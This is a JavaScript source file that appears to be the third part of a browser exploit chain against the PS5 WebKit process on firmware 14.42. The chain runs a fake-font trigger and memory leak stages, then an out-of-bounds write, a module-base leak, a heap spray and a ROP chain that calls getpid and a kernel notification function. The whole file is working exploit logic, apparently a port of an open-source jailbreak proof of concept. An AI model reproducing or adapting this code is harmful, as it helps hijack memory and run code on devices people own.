// Probe v14: 14.42 port of the galberik-userland-2.0 userland chain, part 3.
//
// Source: https://github.com/Andrew-dll/galberik-userland-2.0 (MIT),
// chain files calibrate.js / exploit.js, by Andriushka.exe (Andrew-dll).
// Loaded after galberik-prims-v1.js and galberik-rop-v1.js; main.js calls
// galberik_probe_main(). This replaces the probe v13 K1/setjmp/setcontext
// flow with the full galberik userland chain.
//
// Stages (one sync mark before each trigger, one beacon per result):
//   trigger -> leak chunk -> write16 chars -> OOB base -> write16 chunk
//   -> vtable/base -> ROP build -> GC + final chunk spray -> final round
//   -> ROP (getpid + sceKernelSendNotificationRequest) -> clean return.
// Success = the final trigger returns, the ROP left a nonzero PID at U+r1
// (0x134), and the notify return value at U+r2 (0x13c) is logged. The PS5
// shows the notification "POC, Hi my PS5!" if the notify call succeeded.
// A missing MEASURE-GB-FINAL-ROUND after GB-SYNC-FINAL means the WebProcess
// died in the final trigger or in the ROP.

//#region helpers
function gb_read_chars_u64(str, off) {
  let v = 0n;
  for (let j = 7; j >= 0; j -= 1) v = (v << 8n) | BigInt(str.charCodeAt(off + j) & 0xff);
  return v;
}

function gb_check_trigger() {
  const family = 'galberik_2_0_fake_font_trigger';
  const before = gb_then_getter_calls();
  gb_add_family(family, null);
  gb_install_then_getter(() => {});
  gb_sync_mark('GB-SYNC-TRIGGER', 'stage=trigger|family=' + family);
  let triggerErr = '';
  try {
    gb_measure(family, 10);
  } catch (e) {
    triggerErr = gb_err_text(e);
  } finally {
    gb_restore_then_getter();
  }
  const getterCalls = gb_then_getter_calls() - before;
  gb_log('MEASURE-GB-TRIGGER', 'getterCalls=' + getterCalls + '|family=' + family + '|triggerErr=' + triggerErr);
  if (!(getterCalls > 0)) gb_fail('GB_TRIGGER', { getterCalls, triggerErr });
}
//#endregion

//#region flow
function gb_auto_calibrate() {
  const runtime = {
    keysInGetter: GB_TUNING.keysInGetter,
    spray: GB_TUNING.spray,
    finalSpray: GB_TUNING.finalSpray,
    chunk: null,
    oobBase: null,
    moduleBase: null,
    requestAddr: null,
  };
  gb_check_trigger();
  gb_stage_leak(runtime);
  gb_stage_oob(runtime);
  if (runtime.oobBase === null) gb_fail('GB_OOB_BASE_NULL');
  gb_leak_module_base(runtime);
  const layout = GB_LAYOUT;
  const requestAddr = BigInt(runtime.chunk) + BigInt(layout.dataDelta) + BigInt(layout.inlineRequestOffset);
  if (requestAddr <= 0n) gb_fail('GB_REQUEST_ADDR', { requestAddr: requestAddr.toString(16) });
  runtime.requestAddr = requestAddr;
  if (!runtime.moduleBase) gb_fail('GB_MODULE_BASE_NULL');

  const rop = gb_build_rop_qwords(runtime.moduleBase, runtime.chunk, runtime.requestAddr);
  gb_log(
    'MEASURE-GB-ROP',
    'n=' + rop.q.length +
      '|bytes=' + rop.chainBytes +
      '|base=' + gb_hex64(runtime.moduleBase) +
      '|chunk=' + gb_hex64(runtime.chunk) +
      '|req=' + gb_hex64(runtime.requestAddr) +
      '|pivot=' + gb_hex64(BigInt(runtime.moduleBase) + BigInt(GB_OFFSETS_14_42.wk_pivot)) +
      '|errnoGot=' + gb_hex64(BigInt(runtime.moduleBase) + BigInt(GB_OFFSETS_14_42.wk_errno_got)) +
      '|errnoRva=0x' + GB_OFFSETS_14_42.lk_errno.toString(16) +
      '|getpidRva=0x' + GB_OFFSETS_14_42.lk_getpid.toString(16) +
      '|notifyRva=0x' + GB_OFFSETS_14_42.lk_notify.toString(16),
  );
  for (let i = 0; i < rop.q.length; i += 10) {
    gb_log('MEASURE-GB-ROP-Q-' + (i / 10), rop.q.slice(i, i + 10).map((v) => gb_hex64(v)).join(','));
  }

  gb_drop_string_refs();
  gb_gc_pressure();
  const spray = gb_stage_final_spray(runtime);
  if (spray.length !== runtime.finalSpray || !spray.every((item) => item.length === layout.chars)) {
    gb_fail('GB_FINAL_SPRAY', { expected: runtime.finalSpray, got: spray.length });
  }
  gb_log(
    'MEASURE-GB-FINAL-SPRAY',
    'count=' + spray.length +
      '|chars=' + layout.chars +
      '|chunk=' + gb_hex64(runtime.chunk) +
      '|req=' + gb_hex64(runtime.requestAddr),
  );
  const family = 'galberik_2_0_fake_font_final';
  const result = gb_run_final_round(runtime, family);

  let processId = null;
  let notifyRet = null;
  let hitIndex = -1;
  for (let i = 0; i < spray.length; i += 1) {
    const item = spray[i];
    const value = gb_read_chars_u64(item, layout.objects.r1);
    const nval = gb_read_chars_u64(item, layout.objects.r2);
    if (value !== 0n) {
      processId = value;
      notifyRet = nval;
      hitIndex = i;
      break;
    }
  }
  gb_log(
    'MEASURE-GB-RESULT',
    'returned=1' +
      '|finalHit=' + (result.ok ? 1 : 0) +
      '|pid=' + (processId === null ? 'none' : processId.toString()) +
      '|pidHex=' + (processId === null ? 'none' : gb_hex64(processId)) +
      '|nret=' + (notifyRet === null ? 'none' : notifyRet.toString()) +
      '|hitIdx=' + hitIndex +
      '|triggerErr=' + (result.triggerErr || ''),
  );
  if (processId === null && !result.ok) gb_fail('GB_FINAL_RECLAIM', result.diag);
  if (processId === null) gb_fail('GB_NO_PID', { triggerErr: result.triggerErr || '' });
  return { ok: true, pid: processId, nret: notifyRet, hitIndex, result };
}
//#endregion

//#region entry
function galberik_probe_main() {
  gb_log(
    'MEASURE-GB-ENV',
    'rid=' + GB_RUN_ID +
      '|ua=' + navigator.userAgent +
      '|fw=' + FW_VERSION +
      '|profile=' + GB_FIRMWARE +
      '|src=galberik-userland-2.0' +
      '|offsetCalibrated=' + (typeof OFFSETS !== 'undefined' && OFFSETS.calibrated ? 1 : 0) +
      '|geomCalibrated=' + (typeof GEOMETRY !== 'undefined' && GEOMETRY.calibrated ? 1 : 0),
  );
  const timer = setTimeout(() => {
    if (!gb_terminal) gb_verdict('MEASURE_FAIL INCONCLUSIVE_TIMEOUT', false);
  }, 300000);
  try {
    if (FW_VERSION !== GB_FIRMWARE) gb_fail('GB_FIRMWARE', { fw: FW_VERSION });
    const res = gb_auto_calibrate();
    gb_log('MEASURE-GB-DONE', 'pid=' + res.pid.toString() + '|nret=' + (res.nret === null ? 'none' : res.nret.toString()) + '|beacons=' + gb_beacon_seq);
    gb_verdict('MEASURE_OK pid=' + res.pid.toString() + ' nret=' + (res.nret === null ? 'none' : res.nret.toString()), true);
    clearTimeout(timer);
    return { ok: true, pid: res.pid.toString() };
  } catch (e) {
    try {
      gb_restore_then_getter();
    } catch (ignore) {}
    const msg = gb_err_text(e);
    const extra = gb_data_text(e && e.data);
    gb_log('MEASURE-GB-ABORT', (msg + extra).slice(0, 1500));
    gb_verdict('MEASURE_FAIL ' + msg, false);
    clearTimeout(timer);
    return { ok: false, error: msg };
  }
}
//#endregion
